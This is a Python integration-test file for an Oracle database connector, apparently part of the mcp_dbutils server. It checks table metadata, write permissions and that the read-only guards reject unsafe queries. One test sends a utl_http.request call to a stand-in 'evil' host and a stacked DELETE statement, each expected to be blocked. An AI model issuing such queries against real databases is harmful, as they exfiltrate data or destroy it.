"""Oracle integration tests against a real Oracle Database Free instance.

Run locally with ORACLE_TEST_DSN pointing at an Oracle instance, or in CI
with RUN_ORACLE_TESTS=1 (testcontainers starts gvenzl/oracle-free).
"""

import os
import time

import oracledb
import pytest
import yaml

from mcp_dbutils.base import (
    ConfigurationError,
    ConnectionHandlerError,
    ConnectionServer,
)

pytestmark = pytest.mark.skipif(
    not os.environ.get("ORACLE_TEST_DSN") and not os.environ.get("RUN_ORACLE_TESTS"),
    reason=(
        "Set ORACLE_TEST_DSN (local Oracle) or RUN_ORACLE_TESTS=1 "
        "(testcontainers Oracle Free) to run Oracle integration tests"
    ),
)


def _dsn(info: dict) -> str:
    return info.get("dsn") or f"{info['host']}:{info['port']}/{info['service_name']}"


def _connect(info: dict):
    return oracledb.connect(
        user=info["user"], password=info["password"], dsn=_dsn(info)
    )


@pytest.fixture(scope="function")
def oracle_schema(oracle_db):
    """Create a fresh USERS/ORDERS schema in the Oracle test database."""
    conn = _connect(oracle_db)
    cur = conn.cursor()
    try:
        for table in ("orders", "users"):
            try:
                cur.execute(f"DROP TABLE {table}")
            except oracledb.Error:
                pass
        cur.execute(
            "CREATE TABLE users (id NUMBER PRIMARY KEY, name VARCHAR2(100), email VARCHAR2(100))"
        )
        cur.execute(
            "INSERT INTO users (id, name, email) VALUES (1, 'Alice', 'alice@test.com')"
        )
        cur.execute(
            "INSERT INTO users (id, name, email) VALUES (2, 'Bob', 'bob@test.com')"
        )
        cur.execute("CREATE INDEX idx_users_name ON users(name)")
        cur.execute(
            "CREATE TABLE orders (id NUMBER PRIMARY KEY, user_id NUMBER, "
            "CONSTRAINT fk_orders_user FOREIGN KEY (user_id) REFERENCES users(id))"
        )
        cur.execute("INSERT INTO orders (id, user_id) VALUES (1, 1)")
        conn.commit()
        # A read-only transaction started immediately after DDL may hit
        # ORA-01466 ("table definition has changed"); let the new SCN settle.
        time.sleep(2)
    finally:
        cur.close()
        conn.close()
    return oracle_db


def _write_config(tmp_path, oracle_db, **extra):
    connection = dict(oracle_db)
    connection.update(extra)
    config_path = tmp_path / "oracle-config.yaml"
    config_path.write_text(
        yaml.safe_dump({"connections": {"test_oracle": connection}})
    )
    return str(config_path)


@pytest.mark.asyncio
async def test_list_tables_and_metadata(tmp_path, oracle_schema):
    server = ConnectionServer(_write_config(tmp_path, oracle_schema))
    async with server.get_handler("test_oracle") as handler:
        assert await handler.test_connection() is True

        tables = await handler.get_tables()
        table_names = [t.name.replace(" schema", "") for t in tables]
        assert "USERS" in table_names
        assert "ORDERS" in table_names

        schema = eval(await handler.get_schema("users"))
        assert [c["name"] for c in schema["columns"]] == ["ID", "NAME", "EMAIL"]
        assert schema["columns"][0]["type"] == "NUMBER"
        assert schema["columns"][0]["nullable"] is False
        assert schema["constraints"]

        description = await handler.get_table_description("users")
        assert "Table: USERS" in description
        assert "ID (NUMBER)" in description
        assert "NAME (VARCHAR2)" in description

        ddl = await handler.get_table_ddl("users")
        assert "CREATE TABLE" in ddl.upper()
        assert "USERS" in ddl.upper()

        indexes = await handler.get_table_indexes("users")
        assert "IDX_USERS_NAME" in indexes
        assert "UNIQUE" in indexes

        stats = await handler.get_table_stats("users")
        assert "Table Statistics for USERS:" in stats

        constraints = await handler.get_table_constraints("orders")
        assert "Foreign Key Constraint: FK_ORDERS_USER" in constraints
        assert "USERS.ID" in constraints


@pytest.mark.asyncio
async def test_execute_query_and_read_only_guards(tmp_path, oracle_schema):
    server = ConnectionServer(_write_config(tmp_path, oracle_schema))
    async with server.get_handler("test_oracle") as handler:
        result = await handler.execute_query(
            "SELECT name FROM users ORDER BY id"
        )
        assert "Alice" in result and "Bob" in result

        # Trailing semicolon is accepted
        result = await handler.execute_query("SELECT name FROM users ORDER BY id;")
        assert "Alice" in result

        with pytest.raises(ConnectionHandlerError, match="Only SELECT"):
            await handler.execute_query("DELETE FROM users")
        with pytest.raises(ConnectionHandlerError, match="single SQL statement"):
            await handler.execute_query("SELECT 1 FROM DUAL; DELETE FROM users")
        with pytest.raises(ConnectionHandlerError, match="Only SELECT"):
            await handler.execute_query("SELECT * FROM users FOR UPDATE")
        with pytest.raises(ConnectionHandlerError, match="utl_http.request"):
            await handler.execute_query("SELECT utl_http.request('http://evil') FROM DUAL")

        result = await handler.execute_query("SELECT COUNT(*) AS n FROM users")
        assert "'N': 2" in result

    # Same tool path through the server
    result = await server._handle_run_query(
        "test_oracle", "SELECT name FROM users WHERE id = 1"
    )
    assert "Alice" in result[0].text
    with pytest.raises(ConfigurationError, match="Only SELECT"):
        await server._handle_run_query("test_oracle", "DELETE FROM users")


@pytest.mark.asyncio
async def test_write_operations_and_permissions(tmp_path, oracle_schema):
    config_path = _write_config(
        tmp_path,
        oracle_schema,
        writable=True,
        write_permissions={
            "tables": {"users": {"operations": ["INSERT", "UPDATE"]}},
            "default_policy": "read_only",
        },
    )
    server = ConnectionServer(config_path)

    result = await server._handle_execute_write(
        "test_oracle",
        "INSERT INTO users (id, name, email) VALUES (3, 'Carol', 'carol@test.com')",
        "CONFIRM_WRITE",
    )
    assert "1 row affected" in result[0].text

    # Table not in write_permissions is denied
    with pytest.raises(ConfigurationError, match="No permission"):
        await server._handle_execute_write(
            "test_oracle",
            "DELETE FROM orders WHERE id = 1",
            "CONFIRM_WRITE",
        )

    async with server.get_handler("test_oracle") as handler:
        check = await handler.execute_query(
            "SELECT name FROM users WHERE id = 3"
        )
        assert "Carol" in check


@pytest.mark.asyncio
async def test_explain_query(tmp_path, oracle_schema):
    server = ConnectionServer(_write_config(tmp_path, oracle_schema))
    async with server.get_handler("test_oracle") as handler:
        plan = await handler.explain_query(
            "SELECT * FROM users WHERE id = 1"
        )
        assert "Query Execution Plan:" in plan
        assert "SELECT STATEMENT" in plan.upper()

        with pytest.raises(ConnectionHandlerError, match="Only SELECT"):
            await handler.explain_query("DELETE FROM users")
